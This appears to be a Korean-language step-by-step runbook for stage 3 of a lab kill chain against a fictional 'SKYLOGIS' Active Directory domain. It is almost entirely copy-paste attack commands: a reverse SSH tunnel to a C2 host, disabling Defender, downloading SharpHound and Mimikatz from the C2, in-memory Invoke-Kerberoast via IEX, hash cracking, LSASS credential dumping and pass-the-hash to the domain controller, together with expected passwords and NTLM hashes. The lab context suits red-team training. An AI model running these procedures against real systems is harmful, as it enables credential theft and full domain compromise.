# Stage 3 — 복붙 명령어 모음

> Stage 2 SKY-PC01 셸이 살아 있어야 한다. 순서대로 복사-붙여넣기.

---

## 0. RDP 접속 (Kali)

SSH 터널에 RDP 포워딩 포함:

```
ssh -N -R 0.0.0.0:4444:localhost:4444 -L 3389:10.20.20.10:3389 -i ~/.ssh/id_ed25519 ubuntu@43.201.74.223
```

새 터미널에서 RDP:

```
xfreerdp /v:127.0.0.1 /u:emp-014 /d:SKYLOGIS /p:'SkyUser14!' /dynamic-resolution /cert:ignore /sec:tls
```

---

## 1. Defender 비활성화 + 도구 다운로드 (SKY-PC01)

> RDP 세션 또는 VM 콘솔에서. Windows 보안 → 바이러스 및 위협 방지 → 실시간 보호 끄기.

관리자 cmd에서 Windows Update도 중지:

```
net stop wuauserv
sc config wuauserv start=disabled
```

C2 EC2에 도구 업로드 (Kali):

```
scp -i ~/.ssh/id_ed25519 ~/skylogis-killchain/tools/SharpHound.exe ubuntu@43.201.74.223:/tmp/
scp -i ~/.ssh/id_ed25519 ~/skylogis-killchain/tools/mimikatz.exe ubuntu@43.201.74.223:/tmp/
```

C2 EC2에서 HTTP 서버 (Kali에서):

```
ssh -i ~/.ssh/id_ed25519 ubuntu@43.201.74.223 "cd /tmp && python3 -m http.server 8080 &"
```

SharpHound 다운로드 (SKY-PC01 cmd):

```
curl http://10.30.10.20:8080/SharpHound.exe -o %TEMP%\SharpHound.exe
```

---

## 2. SharpHound AD 수집 (SKY-PC01 cmd)

```
%TEMP%\SharpHound.exe -c All --outputdirectory %TEMP%
```

```
dir %TEMP%\*BloodHound*.zip
```

---

## 2-1. BloodHound 시각화 (Kali)

> SharpHound ZIP을 Kali로 전송 후 legacy BloodHound + neo4j로 분석.

### SharpHound ZIP 전송 (SKY-PC01 → Kali)

SKY-PC01 PowerShell에서 base64 인코딩:

```powershell
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:TEMP\<BloodHound ZIP 파일명>")) | clip
```

Kali에서 디코딩:

```
cat > ~/bh.b64 << 'EOF'
(붙여넣기)
EOF
base64 -d ~/bh.b64 > ~/bloodhound.zip
mkdir -p ~/bh-data && cd ~/bh-data && unzip -o ~/bloodhound.zip
```

### neo4j + legacy BloodHound 실행 (Kali)

```
sudo neo4j start
```

> neo4j 인증 비활성화: `/usr/share/neo4j/conf/neo4j.conf`에 `dbms.security.auth_enabled=false` 추가 후 재시작.

legacy BloodHound 실행:

```
wget https://github.com/BloodHoundAD/BloodHound/releases/download/v4.3.1/BloodHound-linux-x64.zip -O /tmp/bh-legacy.zip
unzip /tmp/bh-legacy.zip -d ~/BloodHound-legacy/
~/BloodHound-legacy/BloodHound-linux-x64/BloodHound --no-sandbox
```

> bolt://localhost:7687 접속, Authentication: No Authentication.

Upload 버튼 → `~/bh-data/` 안의 JSON 7개 전부 업로드.

### 주요 쿼리

Kerberoastable 계정:

```
MATCH (u:User) WHERE u.hasspn=true RETURN u
```

> EMP-011, svc_backup, svc_wms (+ krbtgt) 확인.

EMP-014 → Domain Admins 최단 경로:

```
MATCH p=shortestPath((u:User {name:"EMP-014@SKYLOGIS.LOCAL"})-[*1..]->(g:Group {name:"DOMAIN ADMINS@SKYLOGIS.LOCAL"})) RETURN p
```

> EMP-014 → CanRDP → SKY-PC01 → HasSession(Administrator) → MemberOf → DOMAIN ADMINS.

svc_backup → Domain Admins:

```
MATCH p=shortestPath((u:User {name:"SVC_BACKUP@SKYLOGIS.LOCAL"})-[*1..]->(g:Group {name:"DOMAIN ADMINS@SKYLOGIS.LOCAL"})) RETURN p
```

> svc_backup → MemberOf → DOMAIN ADMINS (직접 멤버, 과도 권한).

---

## 3. Kerberoasting — Invoke-Kerberoast (SKY-PC01 PowerShell)

> Invoke-Kerberoast.ps1을 C2 HTTP에서 메모리 로드.

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://10.30.10.20:8080/Invoke-Kerberoast.ps1')
Invoke-Kerberoast -OutputFormat Hashcat | Select-Object -ExpandProperty Hash | Out-File -FilePath $env:TEMP\tgs.txt
type $env:TEMP\tgs.txt
```

기대 결과: EMP-011, svc_backup, svc_wms 3개 SPN의 TGS 해시.

---

## 4. hashcat 오프라인 크랙 (Kali)

tgs.txt 내용을 RDP에서 복사 → Kali에서 nano로 붙여넣기:

```
nano /tmp/tgs.txt
```

GPU 없으면 john 사용:

```
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt /tmp/tgs.txt
```

GPU 있으면 hashcat:

```
hashcat -m 13100 /tmp/tgs.txt /usr/share/wordlists/rockyou.txt --force --potfile-disable -o /tmp/cracked.txt -D 1
```

기대 결과:

| 계정 | 비밀번호 |
|------|----------|
| EMP-011 | Password1 |
| svc_backup | Qwerty123 |

---

## 5. 권한 상승 — EMP-011 runas (SKY-PC01)

> EMP-011은 GG_ITOps 소속 → 로컬 Administrators 그룹 (D-35, GPO 제한 그룹).

```
runas /user:SKYLOGIS\EMP-011 cmd.exe
```

> 비밀번호 입력: Password1

---

## 6. Mimikatz LSASS 덤프 (SKY-PC01 — EMP-011 관리자 cmd)

EMP-011 cmd에서 UAC 상승 (관리자 cmd 획득):

```
powershell Start-Process cmd -Verb RunAs
```

> UAC 팝업에서 "예" 클릭 (EMP-011이 로컬 Administrators이므로 비밀번호 불필요).

mimikatz 다운로드 (관리자 cmd에서):

```
curl http://10.30.10.20:8080/mimikatz.exe -o C:\Users\Public\mimikatz.exe
```

LSASS 덤프:

```
C:\Users\Public\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
```

기대 결과:

| 계정 | NTLM 해시 |
|------|-----------|
| Administrator | cadfa155985dc9e1a840078bdafa2aa3 |
| EMP-011 | 64f12cddaa88057e06a81b54e73b949b |
| EMP-014 | e0376ac2bcba0742f37215a6aada608d |

> Kerberos 프로바이더에서 Administrator 평문(`Sky@1234`)도 캐시 노출 — Credential Guard 미적용 증거.

---

## 7. Pass-the-Hash → DC (SKY-PC01 — 관리자 cmd)

```
C:\Users\Public\mimikatz.exe "privilege::debug" "sekurlsa::pth /user:Administrator /domain:skylogis.local /ntlm:cadfa155985dc9e1a840078bdafa2aa3" "exit"
```

PtH로 열린 새 cmd에서 DC 접근 확인:

```
dir \\SKY-DC01\C$
```

> DC C$ 디렉토리 목록 출력 = DA 세션 획득 성공.
> `whoami`는 `skylogis\emp-011`로 나온다 — PtH는 네트워크 인증에만 Administrator 해시를 주입하므로 정상.

---

## 완료 확인

- [x] SharpHound 수집 완료
- [x] BloodHound 시각화: Kerberoastable 계정, EMP-014→DA 경로, svc_backup→DA 직접 멤버 확인
- [x] Kerberoasting: EMP-011, svc_backup, svc_wms TGS 획득
- [x] john 크랙: EMP-011(`Password1`), svc_backup(`Qwerty123`) 확보
- [x] EMP-011 runas → UAC 상승 → 로컬 관리자 권한 획득
- [x] Mimikatz LSASS 덤프 → Administrator NTLM 해시 + 평문 확보
- [x] PtH로 SKY-DC01 C$ 접근 성공 (DA 세션)

---

## 참고: 사전 설정

Stage 2의 네트워크 설정이 모두 완료되어 있어야 한다 (Stage 2 COMMANDS.md 하단 참조).

추가로 D-35 설정 필요:

### SKY-PC01 로컬 Administrators에 GG_ITOps 추가

> SKY-PC01 VM 콘솔에서 Administrator로 실행:

```
net localgroup Administrators SKYLOGIS\GG_ITOps /add
```

### C2 EC2에 Invoke-Kerberoast.ps1 업로드

Kali에서:

```
ssh -i ~/.ssh/id_ed25519 ubuntu@43.201.74.223 "curl -s -o /tmp/Invoke-Kerberoast.ps1 https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/credentials/Invoke-Kerberoast.ps1"
```
